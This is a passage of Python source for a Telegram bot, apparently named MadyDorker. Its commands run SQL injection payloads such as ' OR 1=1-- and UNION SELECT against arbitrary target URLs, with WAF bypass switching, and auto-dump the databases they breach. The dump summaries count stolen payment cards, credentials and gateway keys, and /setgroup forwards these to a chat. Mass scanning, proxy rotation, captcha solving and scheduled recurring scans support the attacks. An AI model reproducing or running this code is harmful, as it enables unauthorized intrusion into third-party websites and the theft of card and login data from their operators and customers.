            POST, JSON injection — then auto-dumps if vulnerable.

        /inject <url> <payload>
            Sends payload as-is to every parameter. Shows raw response
            snippet so you can inspect for errors/leaks.

    Examples:
        /inject https://target.com/page.php?id=1
        /inject https://target.com/page.php?id=1 ' OR 1=1--
        /inject https://target.com/page.php?id=1 1 UNION SELECT 1,2,3,4,5--
    """
    if not await require_auth(update):
        return

    args = context.args
    if not args:
        await update.message.reply_text(
            "<b>💉 Manual Injection</b>\n\n"
            "<b>Usage:</b>\n"
            "<code>/inject &lt;url&gt;</code> — full auto-scan + dump\n"
            "<code>/inject &lt;url&gt; &lt;payload&gt;</code> — send raw payload\n\n"
            "<b>Examples:</b>\n"
            "<code>/inject https://target.com/page.php?id=1</code>\n"
            "<code>/inject https://target.com/page.php?id=1 ' OR 1=1--</code>\n"
            "<code>/inject https://target.com/page.php?id=1 1 UNION SELECT 1,2,3,4,5--</code>",
            parse_mode="HTML",
        )
        return

    url = args[0]
    payload = " ".join(args[1:]) if len(args) > 1 else None

    # Validate URL
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    p = get_pipeline()
    import aiohttp
    from urllib.parse import urlparse as _urlparse, parse_qs, urlencode, urlunparse

    if payload:
        # ── Raw payload mode: inject payload into every parameter ──
        await update.message.reply_text(
            f"💉 Injecting raw payload into <code>{url[:80]}</code>\n"
            f"Payload: <code>{payload[:200]}</code>",
            parse_mode="HTML",
        )

        parsed = _urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params:
            await update.message.reply_text(
                "⚠️ No query parameters found in URL.\n"
                "Add parameters like: <code>?id=1&amp;cat=2</code>",
                parse_mode="HTML",
            )
            return

        results_text = "<b>💉 Injection Results</b>\n\n"
        try:
            timeout = aiohttp.ClientTimeout(total=30)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                for param_name in params:
                    # Build injected URL — replace this param's value with payload
                    injected_params = {k: v[0] for k, v in params.items()}
                    injected_params[param_name] = payload
                    injected_query = urlencode(injected_params)
                    injected_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, injected_query, parsed.fragment,
                    ))

                    try:
                        async with session.get(injected_url, ssl=False, allow_redirects=True) as resp:
                            status = resp.status
                            body = await resp.text(errors="replace")
                            body_len = len(body)

                            # Check for SQL error signatures
                            error_sigs = [
                                "mysql_", "mysqli_", "SQL syntax", "mysql_fetch",
                                "Warning:", "ORA-", "PG::Error", "SQLSTATE",
                                "Unclosed quotation", "near \"", "syntax error",
                                "Microsoft OLE DB", "ODBC SQL Server", "JET Database",
                                "PostgreSQL", "supplied argument is not a valid MySQL",
                                "You have an error in your SQL",
                                "unterminated quoted string", "quoted string not properly terminated",
                                "MariaDB", "SQLite3::", "sqlite_", "sqlite3.",
                            ]
                            found_errors = [sig for sig in error_sigs if sig.lower() in body.lower()]

                            # Extract snippet around error
                            snippet = ""
                            if found_errors:
                                idx = body.lower().find(found_errors[0].lower())
                                start = max(0, idx - 100)
                                snippet = body[start:start + 400].strip()
                                # HTML-escape for Telegram
                                import html as html_mod
                                snippet = html_mod.escape(snippet)

                            results_text += f"<b>🎯 Param:</b> <code>{param_name}</code>\n"
                            results_text += f"  Status: {status} | Size: {body_len}\n"
                            if found_errors:
                                results_text += f"  🔴 <b>SQL ERRORS: {', '.join(found_errors[:5])}</b>\n"
                                if snippet:
                                    results_text += f"  <pre>{snippet[:300]}</pre>\n"
                            else:
                                # Show first meaningful content snippet
                                import html as html_mod
                                clean = body[:300].strip()
                                results_text += f"  Response: <code>{html_mod.escape(clean[:150])}</code>\n"
                            results_text += "\n"
                    except Exception as e:
                        results_text += f"<b>🎯 Param:</b> <code>{param_name}</code>\n"
                        results_text += f"  ❌ Error: {str(e)[:100]}\n\n"

        except Exception as e:
            results_text += f"❌ Session error: {str(e)[:200]}\n"

        # Send results (split if needed)
        if len(results_text) > 4000:
            parts = [results_text[i:i + 4000] for i in range(0, len(results_text), 4000)]
            for part in parts:
                await update.message.reply_text(part, parse_mode="HTML")
        else:
            await update.message.reply_text(results_text, parse_mode="HTML")

    else:
        # ── Auto-scan mode: full SQLi scan + auto-dump ──
        await update.message.reply_text(
            f"💉 Running full SQLi scan on:\n<code>{url[:120]}</code>\n\n"
            f"Testing: URL params → Cookies → Headers → POST → JSON\n"
            f"If vulnerable → auto-dump (union → error → blind → DIOS)",
            parse_mode="HTML",
        )

        try:
            sqli_results = []
            dump_results = []

            timeout = aiohttp.ClientTimeout(total=120)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                # Phase 1: WAF detection
                waf_name = None
                if p.waf_detector:
                    try:
                        waf_info = await p.waf_detector.detect(url, session)
                        if waf_info and waf_info.waf:
                            waf_name = waf_info.waf
                            await update.message.reply_text(
                                f"🛡️ WAF detected: <b>{waf_name}</b> — using bypass payloads",
                                parse_mode="HTML",
                            )
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass

                # Phase 2: SQLi scanning
                if p.sqli_scanner:
                    sqli_results = await p.sqli_scanner.scan(url, session, waf_name=waf_name)

                if sqli_results:
                    # Report findings
                    for r in sqli_results:
                        text = (
                            f"🔴 <b>SQLi CONFIRMED!</b>\n"
                            f"  Type: {r.injection_type}\n"
                            f"  Param: <code>{r.parameter}</code>\n"
                            f"  DBMS: {r.dbms}\n"
                            f"  Payload: <code>{r.payload[:200]}</code>"
                        )
                        await update.message.reply_text(text, parse_mode="HTML")

                    # Phase 3: Auto-dump
                    if p.auto_dumper:
                        await update.message.reply_text("📦 Starting auto-dump pipeline...")
                        for r in sqli_results:
                            try:
                                dump_data = await p.auto_dumper.auto_dump(r, session, waf_name=waf_name)
                                if dump_data:
                                    dump_results.append(dump_data)
                                    summary = (
                                        f"📦 <b>Dump Complete</b>\n"
                                        f"  DB: {dump_data.database or '?'} ({dump_data.dbms or '?'})\n"
                                        f"  Tables: {dump_data.tables_found}\n"
                                        f"  Rows: {dump_data.total_rows}\n"
                                    )
                                    if dump_data.cards:
                                        summary += f"  💳 Cards: {len(dump_data.cards)}\n"
                                    if dump_data.credentials:
                                        summary += f"  🔐 Credentials: {len(dump_data.credentials)}\n"
                                    if dump_data.gateway_keys:
                                        summary += f"  🔑 Gateway Keys: {len(dump_data.gateway_keys)}\n"
                                    await update.message.reply_text(summary, parse_mode="HTML")
                            except Exception as e:
                                await update.message.reply_text(
                                    f"⚠️ Dump error: {str(e)[:200]}",
                                    parse_mode="HTML",
                                )
                else:
                    await update.message.reply_text(
                        "⚪ No SQL injection found.\n"
                        "Try with a different URL or use /inject with a custom payload.",
                        parse_mode="HTML",
                    )

        except Exception as e:
            await update.message.reply_text(
                f"❌ Injection error: {str(e)[:300]}",
                parse_mode="HTML",
            )


async def cmd_authscan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /authscan command — authenticated scan with session cookies.

    Usage:
        /authscan <url> cookie1=value1 cookie2=value2
        /authscan <url> "Cookie: session=abc123; token=xyz"
        /authscan <url> session=abc123

    Scans behind login walls by injecting your session cookies.
    Uses Playwright (JS rendering) + cookie injection to access
    authenticated dashboards, admin panels, API endpoints.
    """
    if not await require_owner(update): return
    if not context.args or len(context.args) < 2:
        await update.message.reply_text(
            "<b>🔐 Authenticated Scan</b>\n\n"
            "Usage:\n"
            "<code>/authscan https://site.com session=abc123 token=xyz</code>\n"
            '<code>/authscan https://site.com "Cookie: name=val; name2=val"</code>\n\n'
            "Scans behind login walls using your session cookies.\n"
            "Uses Playwright + FlareSolverr for full JS rendering.\n\n"
            "Steps:\n"
            "1. Log into the target site in your browser\n"
            "2. Copy your session cookies from DevTools\n"
            "3. Run /authscan with the URL and cookies\n\n"
            "The scanner will:\n"
            "• Render the page with your cookies (sees dashboard)\n"
            "• Intercept all API calls the page makes\n"
            "• Discover forms/params in the rendered DOM\n"
            "• Analyze JS bundles for hidden endpoints\n"
            "• Bruteforce API paths with your session\n"
            "• Test discovered endpoints for SQLi",
            parse_mode="HTML",
        )
        return

    chat_id = update.effective_chat.id
    existing = scan_tasks.get(chat_id)
    if existing and not existing.done():
        await update.message.reply_text(
            "⚠️ A scan is already running. Use /stopscan to cancel it first."
        )
        return

    url = context.args[0]
    if not url.startswith("http"):
        url = "https://" + url

    # F2: SSRF protection
    if _is_internal_url(url):
        await update.message.reply_text("⛔ Scanning internal/private IPs is not allowed.")
        return

    # Parse cookies from remaining args
    cookie_args = " ".join(context.args[1:])
    cookies = {}

    # Try "Cookie: name=val; name2=val" format
    if cookie_args.startswith('"') or cookie_args.startswith("Cookie:"):
        cookie_str = cookie_args.strip('"').strip("'")
        if cookie_str.startswith("Cookie:"):
            cookie_str = cookie_str[7:].strip()
        for pair in cookie_str.split(";"):
            pair = pair.strip()
            if "=" in pair:
                k, v = pair.split("=", 1)
                cookies[k.strip()] = v.strip()
    else:
        # Try name=value name2=value2 format
        for arg in context.args[1:]:
            if "=" in arg:
                k, v = arg.split("=", 1)
                cookies[k.strip()] = v.strip()

    if not cookies:
        await update.message.reply_text(
            "❌ No cookies parsed. Use format:\n"
            "<code>/authscan URL session=value token=value</code>",
            parse_mode="HTML",
        )
        return

    cookie_names = ", ".join(cookies.keys())
    await update.message.reply_text(
        f"🔐 <b>Authenticated Scan Starting</b>\n"
        f"🌐 Target: <code>{url}</code>\n"
        f"🍪 Cookies: {cookie_names}\n\n"
        f"Phase 1: Playwright SPA Rendering (with cookies)\n"
        f"Phase 2: JS Bundle Analysis\n"
        f"Phase 3: API Endpoint Discovery (authenticated)\n"
        f"Phase 4: Full scan pipeline on discoveries\n\n"
        f"Use /stopscan to cancel.",
        parse_mode="HTML",
    )

    async def _run_authscan():
        try:
            await _do_authscan(update, url, cookies)
        except asyncio.CancelledError:
            await update.message.reply_text("🛑 Authenticated scan cancelled.")
        except Exception as e:
            logger.error(f"Authscan error: {e}")
            await update.message.reply_text(f"❌ Authscan error: {str(e)[:200]}")
        finally:
            scan_tasks.pop(chat_id, None)

    task = asyncio.create_task(_run_authscan())
    scan_tasks[chat_id] = task


async def _do_authscan(update: Update, url: str, cookies: Dict[str, str]):
    """Authenticated domain scanner — uses injected cookies to scan behind login walls."""
    p = get_pipeline()

    from urllib.parse import urlparse as _urlparse

    parsed = _urlparse(url)
    base_domain = parsed.netloc
    base_url = f"{parsed.scheme}://{base_domain}"

    all_discovered_endpoints = set()
    all_param_urls = set()
    all_secrets = []
    all_api_calls = []
    detected_framework = ""

    # ═══ Phase 1: Browser SPA Rendering with cookies ═══
    await update.message.reply_text(
        "⏳ Phase 1: Rendering authenticated page with headless browser...", parse_mode="HTML"
    )

    spa_result = None
    try:
        if _HAS_PLAYWRIGHT or _HAS_CAMOUFOX:
            spa_result = await spa_extract(
                url,
                cookies=cookies,
                wait_seconds=5.0,
                scroll=True,
                intercept_api=True,
            )
        else:
            spa_result = await spa_extract_with_flaresolverr(url, cookies=cookies)

        if spa_result and not spa_result.error:
            detected_framework = spa_result.framework

            msg = f"🌐 <b>Authenticated Page Rendered</b>\n"
            msg += f"  Title: {spa_result.title[:60]}\n" if spa_result.title else ""
            if spa_result.framework:
                msg += f"  Framework: <b>{spa_result.framework}</b>\n"
            msg += f"  Forms: {len(spa_result.forms)}\n"
            msg += f"  Links: {len(spa_result.internal_links)}\n"
            msg += f"  Param URLs: {len(spa_result.param_urls)}\n"
            msg += f"  API calls intercepted: {len(spa_result.api_calls)}\n"
            msg += f"  Cookies set: {len(spa_result.cookies)}\n"

            if spa_result.api_calls:
                msg += "\n  <b>Intercepted API Calls:</b>\n"
                for ac in spa_result.api_calls[:8]:
                    msg += f"    {ac.get('method', 'GET')} <code>{ac.get('url', '')[:70]}</code>\n"
                if len(spa_result.api_calls) > 8:
                    msg += f"    ... +{len(spa_result.api_calls) - 8} more\n"

            await update.message.reply_text(msg, parse_mode="HTML")

            # Collect discoveries
            for pu in spa_result.param_urls:
                all_param_urls.add(pu)
            for il in spa_result.internal_links:
                all_discovered_endpoints.add(il)
            all_api_calls.extend(spa_result.api_calls)

            for ac in spa_result.api_calls:
                ac_url = ac.get("url", "")
                if ac_url:
                    all_discovered_endpoints.add(ac_url)
                    ac_parsed = _urlparse(ac_url)
                    if ac_parsed.query:
                        all_param_urls.add(ac_url)
        elif spa_result:
            await update.message.reply_text(
                f"⚠️ SPA rendering error: {spa_result.error[:200]}", parse_mode="HTML"
            )
    except Exception as e:
        await update.message.reply_text(
            f"⚠️ SPA rendering failed: {str(e)[:200]}", parse_mode="HTML"
        )

    # ═══ Phase 2: JS Bundle Analysis with cookies ═══
    await update.message.reply_text(
        "⏳ Phase 2: JS Bundle Analysis (authenticated)...", parse_mode="HTML"
    )

    js_result = None
    try:
        # Use rendered HTML from SPA extraction if available
        html_content = (
            spa_result.rendered_html
            if spa_result and spa_result.rendered_html
            else None
        )

        js_result = await analyze_js_bundles(
            url,
            cookies=cookies,
            html_content=html_content,
        )

        if js_result.api_endpoints or js_result.secrets:
            detected_framework = detected_framework or js_result.framework

            msg = (
                f"🔬 <b>JS Bundle Analysis</b> ({js_result.js_files_analyzed} files)\n"
            )
            if js_result.api_endpoints:
                msg += f"  API endpoints: {len(js_result.api_endpoints)}\n"
                for ep in js_result.api_endpoints[:5]:
                    msg += f"    {ep.method} <code>{ep.url[:70]}</code>\n"
            if js_result.secrets:
                msg += f"  Secrets: {len(js_result.secrets)}\n"
                for s in js_result.secrets[:3]:
                    msg += f"    [{s.secret_type}] {s.value[:40]}...\n"
            if js_result.page_routes:
                msg += f"  Routes: {len(js_result.page_routes)}\n"

            await update.message.reply_text(msg, parse_mode="HTML")

            # Attach zip of all JS findings
            await p.reporter.report_js_analysis(
                url, js_result, caption_text=""
            )

            for ep in js_result.api_endpoints:
                all_discovered_endpoints.add(ep.url)
                ep_p = _urlparse(ep.url)
                if ep_p.query:
                    all_param_urls.add(ep.url)

            for s in js_result.secrets:
                all_secrets.append(
                    ExtractedSecret(
                        url=url,
                        type=s.secret_type,
                        category="js_bundle",
                        key_name=getattr(s, "key_name", s.secret_type),
                        value=s.value,
                        confidence=s.confidence,
                        context=getattr(s, "source_file", ""),
                    )
                )

            for route in js_result.page_routes:
                if route.startswith("/"):
                    all_discovered_endpoints.add(base_url + route)
    except Exception as e:
        logger.error(f"JS analysis error in authscan: {e}")

    # ═══ Phase 3: API Bruteforce with cookies ═══
    await update.message.reply_text(
        "⏳ Phase 3: API Endpoint Discovery (authenticated)...", parse_mode="HTML"
    )

    api_result = None
    try:
        custom_paths = []
        if js_result and js_result.page_routes:
            for route in js_result.page_routes:
                if route.startswith("/"):
                    custom_paths.append(route)
                    if not route.startswith("/api/"):
                        custom_paths.append(f"/api{route}")

        api_result = await bruteforce_api(
            url=url,
            framework=detected_framework,
            cookies=cookies,
            custom_paths=custom_paths if custom_paths else None,
        )

        if api_result.endpoints_found:
            msg = f"🔨 <b>API Discovery</b> ({api_result.endpoints_probed} probed)\n"
            msg += f"  Open: {len(api_result.open_endpoints)}\n"
            msg += f"  Auth-required: {len(api_result.auth_endpoints)}\n"

            for ep in api_result.open_endpoints[:5]:
                msg += f"  ✅ {ep.method} <code>{ep.url[:70]}</code> [{ep.status}]\n"
                if ep.reason:
                    msg += f"      → {ep.reason[:80]}\n"

            if api_result.graphql_introspection:
                msg += "  📊 <b>GraphQL introspection OPEN!</b>\n"

            await update.message.reply_text(msg, parse_mode="HTML")

            for ep in api_result.endpoints_found:
                all_discovered_endpoints.add(ep.url)
                ep_p = _urlparse(ep.url)
                if ep_p.query:
                    all_param_urls.add(ep.url)
    except Exception as e:
        logger.error(f"API bruteforce error in authscan: {e}")

    # ═══ Phase 4: Run full _do_scan on URL if we found stuff ═══
    total_found = len(all_discovered_endpoints) + len(all_param_urls)

    await update.message.reply_text(
        f"📊 <b>Auth Scan Discovery Summary</b>\n"
        f"  Total endpoints: {len(all_discovered_endpoints)}\n"
        f"  Param URLs: {len(all_param_urls)}\n"
        f"  API calls intercepted: {len(all_api_calls)}\n"
        f"  Secrets found: {len(all_secrets)}\n"
        f"  Framework: {detected_framework or 'unknown'}\n\n"
        f"Now running full scan pipeline on discoveries...",
        parse_mode="HTML",
    )

    # Run the standard _do_scan which includes the SPA intelligence phase
    await _do_scan(update, url)


async def cmd_mass(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mass command — scan up to 25 URLs in sequence.

    Usage:
        /mass url1 url2 url3 ...
        /mass url1
              url2
              url3
    """
    if not await require_owner(update): return
    if not context.args:
        await update.message.reply_text(
            "<b>Usage:</b> /mass url1 url2 url3 ...\n\n"
            "Scans up to 25 URLs in sequence through the full pipeline "
            "(WAF + Secrets + Crawl + FlareSolverr + SQLi + Dump).\n\n"
            "<i>Paste URLs separated by spaces or newlines.</i>",
            parse_mode="HTML",
        )
        return

    chat_id = update.effective_chat.id

    # Check if a scan is already running
    existing = scan_tasks.get(chat_id)
    if existing and not existing.done():
        await update.message.reply_text(
            "⚠️ A scan is already running. Use /stopscan to cancel it first."
        )
        return

    # Normalize URLs
    raw_urls = context.args[:]
    urls = []
    for u in raw_urls:
        u = u.strip().rstrip(",").strip()
        if not u:
            continue
        if not u.startswith("http"):
            u = "https://" + u
        urls.append(u)

    if not urls:
        await update.message.reply_text("❌ No valid URLs provided.")
        return

    if len(urls) > 25:
        await update.message.reply_text(
            f"⚠️ Too many URLs ({len(urls)}). Max is <b>25</b>. Trimming to first 25.",
            parse_mode="HTML",
        )
        urls = urls[:25]

    # F2: SSRF protection
    urls = [u for u in urls if not _is_internal_url(u)]
    if not urls:
        await update.message.reply_text("⛔ All URLs resolve to internal/private IPs.")
        return

    # Deduplicate while preserving order
    seen = set()
    deduped = []
    for u in urls:
        if u not in seen:
            seen.add(u)
            deduped.append(u)
    urls = deduped

    url_list_text = "\n".join(
        f"  {i + 1}. <code>{u[:80]}</code>" for i, u in enumerate(urls)
    )
    await update.message.reply_text(
        f"🚀 <b>Mass Scan Starting — {len(urls)} URLs</b>\n\n"
        f"{url_list_text}\n\n"
        f"Each URL goes through the full pipeline:\n"
        f"WAF → Secrets → Deep Crawl (+ FlareSolverr) → SQLi → Dump\n\n"
        f"Use /stopscan to cancel.",
        parse_mode="HTML",
    )

    async def _run_mass():
        completed = 0
        failed = 0
        findings_summary = []  # (url, summary_str)
        try:
            for idx, url in enumerate(urls, 1):
                # Check if cancelled
                if asyncio.current_task().cancelled():
                    raise asyncio.CancelledError()

                await update.message.reply_text(
                    f"\n{'━' * 30}\n"
                    f"🔍 <b>[{idx}/{len(urls)}] Scanning:</b>\n"
                    f"<code>{url}</code>",
                    parse_mode="HTML",
                )

                try:
                    await _do_scan(update, url)
                    completed += 1
                    findings_summary.append((url, "✅"))
                except asyncio.CancelledError:
                    raise
                except Exception as e:
                    failed += 1
                    findings_summary.append((url, f"❌ {str(e)[:80]}"))
                    logger.error(f"[Mass] Scan failed for {url}: {e}")
                    await update.message.reply_text(
                        f"❌ Scan failed for <code>{url[:80]}</code>: {str(e)[:200]}",
                        parse_mode="HTML",
                    )

            # Final summary
            summary_lines = []
            for u, status in findings_summary:
                domain = urlparse(u).netloc or u[:40]
                summary_lines.append(f"  {status} {domain}")

            await update.message.reply_text(
                f"\n{'━' * 30}\n"
                f"📊 <b>Mass Scan Complete</b>\n\n"
                f"Total: <b>{len(urls)}</b> | "
                f"Done: <b>{completed}</b> | "
                f"Failed: <b>{failed}</b>\n\n" + "\n".join(summary_lines),
                parse_mode="HTML",
            )
        except asyncio.CancelledError:
            await update.message.reply_text(
                f"🛑 Mass scan cancelled after {completed}/{len(urls)} URLs."
            )
        except Exception as e:
            logger.error(f"Mass scan error: {e}")
            await update.message.reply_text(f"❌ Mass scan error: {str(e)[:200]}")
        finally:
            scan_tasks.pop(chat_id, None)

    task = asyncio.create_task(_run_mass())
    scan_tasks[chat_id] = task


async def cmd_setgroup(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /setgroup — set this chat as the report group for all findings."""
    if not await require_owner(update): return
    p = get_pipeline()
    chat_id = update.effective_chat.id
    chat = update.effective_chat

    if context.args and context.args[0].lower() == "off":
        p.set_report_group(None)
        p._report_chat_id = None
        await update.message.reply_text(
            "📤 Report group disabled. Findings will only go to the dorking chat."
        )
        return

    p.set_report_group(chat_id)
    chat_title = chat.title or chat.first_name or str(chat_id)
    await update.message.reply_text(
        f"📤 <b>Report group set!</b>\n\n"
        f"Chat: <b>{chat_title}</b> ({chat_id})\n\n"
        f"All findings (SQLi, secrets, gateways, cards, API keys) "
        f"will be automatically forwarded here.\n\n"
        f"Hourly export summaries will also be posted.\n"
        f"Use <code>/setgroup off</code> to disable.",
        parse_mode="HTML",
    )


async def cmd_export(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /export — immediately generate and send an export .txt file."""
    if not await require_owner(update): return
    p = get_pipeline()

    await update.message.reply_text("📁 Generating export...")

    filepath = await p._write_export()
    if not filepath:
        await update.message.reply_text("❌ Export failed — check logs.")
        return

    stats = p.get_stats()

    # Send as document
    try:
        with open(filepath, "rb") as f:
            await update.message.reply_document(
                document=f,
                filename=os.path.basename(filepath),
                caption=(
                    f"📁 MadyDorker Export\n"
                    f"URLs: {stats['urls_scanned']} | "
                    f"SQLi: {stats['sqli_vulns']} | "
                    f"Secrets: {stats['secrets_found']} | "
                    f"Gateways: {stats['gateways_found']} | "
                    f"Cards: {stats['cards_found']}"
                ),
            )
    except Exception as e:
        await update.message.reply_text(
            f"📁 Export saved to:\n<code>{filepath}</code>\n\n"
            f"(Could not send as document: {str(e)[:100]})",
            parse_mode="HTML",
        )


async def cmd_report(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /report — generate and send an HTML report with all findings."""
    if not await require_owner(update):
        return
    p = get_pipeline()

    await update.message.reply_text("📊 Generating HTML report...")

    try:
        if p.reporter:
            # Generate HTML report
            import os as _os
            _os.makedirs("exports", exist_ok=True)
            report_path = await p.reporter.generate_html_report_async("exports/report.html")
            if report_path and _os.path.exists(report_path):
                stats = p.get_stats()
                with open(report_path, "rb") as f:
                    await update.message.reply_document(
                        document=f,
                        filename="madydorker_report.html",
                        caption=(
                            f"📊 MadyDorker HTML Report\n"
                            f"URLs: {stats.get('urls_scanned', 0)} | "
                            f"SQLi: {stats.get('sqli_vulns', 0)} | "
                            f"Secrets: {stats.get('secrets_found', 0)} | "
                            f"XSS: {stats.get('xss_found', 0)} | "
                            f"CMDi: {stats.get('cmdi_found', 0)} | "
                            f"IDOR: {stats.get('idor_found', 0)}"
                        ),
                    )
            else:
                await update.message.reply_text("❌ Report generation failed — no output file.")
        else:
            await update.message.reply_text("❌ Reporter not initialized.")
    except Exception as e:
        await update.message.reply_text(
            f"❌ Report error: {str(e)[:200]}",
            parse_mode="HTML",
        )


async def cmd_schedule(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /schedule — manage scheduled/recurring scans.
    
    /schedule start [interval_hours] — Start recurring scans
    /schedule stop — Stop recurring scans
    /schedule status — Show schedule status
    """
    if not await require_owner(update):
        return
    p = get_pipeline()

    if not context.args:
        await update.message.reply_text(
            "⏰ <b>Scheduled Scans</b>\n\n"
            "Usage:\n"
            "  /schedule start [hours] — Start recurring scans (default: 24h)\n"
            "  /schedule stop — Stop scheduled scans\n"
            "  /schedule status — Show schedule info",
            parse_mode="HTML",
        )
        return

    subcmd = context.args[0].lower()

    if subcmd == "start":
        interval_hours = 24
        if len(context.args) > 1:
            try:
                interval_hours = float(context.args[1])
                if interval_hours < 0.5:
                    interval_hours = 0.5
            except ValueError:
                pass

        interval_secs = int(interval_hours * 3600)

        # Cancel existing schedule if any
        if "recurring" in p._scheduled_tasks:
            p._scheduled_tasks["recurring"].cancel()

        async def _recurring_scan():
            while True:
                await asyncio.sleep(interval_secs)
                try:
                    logger.info(f"[Schedule] Starting recurring scan (interval: {interval_hours}h)")
                    if p.reporter:
                        try:
                            await p.reporter.send_message(
                                f"⏰ <b>Scheduled scan starting</b> (every {interval_hours}h)"
                            )
                        except Exception:
                            pass
                    # Run a cycle by starting the pipeline
                    await p.run_single_cycle()
                except asyncio.CancelledError:
                    break
                except Exception as e:
                    logger.error(f"[Schedule] Recurring scan error: {e}")

        task = asyncio.create_task(_recurring_scan())
        p._scheduled_tasks["recurring"] = task

        await update.message.reply_text(
            f"⏰ <b>Scheduled Scan Active</b>\n\n"
            f"Interval: every {interval_hours}h ({interval_secs}s)\n"
            f"Next run: ~{interval_hours}h from now\n\n"
            f"Use /schedule stop to cancel.",
            parse_mode="HTML",
        )

    elif subcmd == "stop":
        if "recurring" in p._scheduled_tasks:
            p._scheduled_tasks["recurring"].cancel()
            del p._scheduled_tasks["recurring"]
            await update.message.reply_text("⏰ Scheduled scans stopped.")
        else:
            await update.message.reply_text("⏰ No scheduled scans running.")

    elif subcmd == "status":
        active = []
        for name, task in p._scheduled_tasks.items():
            if not task.done():
                active.append(name)
        if active:
            await update.message.reply_text(
                f"⏰ <b>Schedule Status</b>\n\n"
                f"Active tasks: {', '.join(active)}\n"
                f"Running: ✅",
                parse_mode="HTML",
            )
        else:
            await update.message.reply_text("⏰ No scheduled tasks running.")
    else:
        await update.message.reply_text("❌ Unknown subcommand. Use: start, stop, status")


async def cmd_firecrawl(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show Firecrawl status and usage."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not p.config.firecrawl_enabled or not p.config.firecrawl_api_key:
        await update.message.reply_text(
            "❌ Firecrawl is not configured. Set FIRECRAWL_API_KEY env var."
        )
        return

    fc_status = "✅ Enabled"
    mode = "Fallback only" if p.config.firecrawl_as_fallback else "Primary engine"
    scrape = "✅" if p.config.firecrawl_scrape_enabled else "❌"
    crawl = "✅" if p.config.firecrawl_crawl_enabled else "❌"

    # Get engine stats
    fc_stats = p.searcher.health.get_stats().get("firecrawl", {})

    text = (
        f"🔥 <b>Firecrawl Status</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Status: {fc_status}\n"
        f"Mode: {mode}\n"
        f"Search: ✅ | Scrape: {scrape} | Crawl: {crawl}\n"
        f"Search Limit: {p.config.firecrawl_search_limit} results/query\n"
        f"Crawl Limit: {p.config.firecrawl_crawl_limit} pages\n"
        f"Proxy Mode: {p.config.firecrawl_proxy_mode}\n\n"
        f"<b>Engine Stats:</b>\n"
        f"Searches: {fc_stats.get('success', 0)} ok / {fc_stats.get('fail', 0)} fail\n"
        f"Rate: {fc_stats.get('rate', 'N/A')}\n"
        f"Available: {'✅' if fc_stats.get('available', True) else '❌ cooled down'}"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_captcha(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show captcha solver status, balances, and stats."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not p.captcha_solver or not p.captcha_solver.available:
        await update.message.reply_text(
            "🧩 <b>Captcha Solver</b>\n\n"
            "❌ Not configured. Set API keys in config:\n"
            "<code>TWOCAPTCHA_API_KEY</code>\n"
            "<code>NOPECHA_API_KEY</code>\n"
            "<code>ANTICAPTCHA_API_KEY</code>",
            parse_mode="HTML",
        )
        return

    stats = p.captcha_solver.get_stats()

    # Get balances (async)
    balances = await p.captcha_solver.get_balances()
    bal_lines = []
    for prov, bal in balances.items():
        if bal < 0:
            bal_lines.append(f"  {prov}: ⚠️ error")
        else:
            bal_lines.append(f"  {prov}: ${bal:.4f}")
    bal_text = "\n".join(bal_lines) if bal_lines else "  No providers"

    # Per-type breakdown
    type_lines = []
    for ctype, s in stats.get("by_type", {}).items():
        total = s["solved"] + s["failed"]
        rate = f"{s['solved'] / total:.0%}" if total else "N/A"
        type_lines.append(f"  {ctype}: {s['solved']}✅ {s['failed']}❌ ({rate})")
    type_text = "\n".join(type_lines) if type_lines else "  No solves yet"

    # Per-provider breakdown
    prov_lines = []
    for prov, s in stats.get("by_provider", {}).items():
        total = s["solved"] + s["failed"]
        rate = f"{s['solved'] / total:.0%}" if total else "N/A"
        prov_lines.append(f"  {prov}: {s['solved']}✅ {s['failed']}❌ ({rate})")
    prov_text = "\n".join(prov_lines) if prov_lines else "  No solves yet"

    text = (
        f"🧩 <b>Captcha Solver Status</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Status: ✅ Enabled\n"
        f"Providers: {', '.join(stats['providers'])}\n"
        f"Auto-solve search: {'✅' if stats['auto_solve_search'] else '❌'}\n"
        f"Auto-solve target: {'✅' if stats['auto_solve_target'] else '❌'}\n\n"
        f"<b>Balances:</b>\n{bal_text}\n\n"
        f"<b>Stats:</b>\n"
        f"  Attempts: {stats['total_attempts']}\n"
        f"  Solved: {stats['total_solved']}\n"
        f"  Failed: {stats['total_failed']}\n"
        f"  Rate: {stats['success_rate']}\n"
        f"  Cost: {stats['total_cost']}\n"
        f"  Avg time: {stats['avg_solve_time']}\n\n"
        f"<b>By Type:</b>\n{type_text}\n\n"
        f"<b>By Provider:</b>\n{prov_text}"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_proxy(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /proxy command — show proxy pool status and stats."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not p.proxy_manager or not p.proxy_manager.has_proxies:
        await update.message.reply_text(
            "🔄 <b>Proxy Manager</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Status: ❌ Disabled (no proxies loaded)\n\n"
            "Configure proxy_files in config_v3.py and set use_proxies=True",
            parse_mode="HTML",
        )
        return

    stats = p.proxy_manager.get_stats()

    # Country breakdown (top 5)
    country_lines = []
    countries = p.proxy_manager.get_country_breakdown()
    for country, count in list(countries.items())[:5]:
        country_lines.append(f"  {country}: {count}")
    country_text = "\n".join(country_lines) if country_lines else "  Unknown"

    # Source breakdown
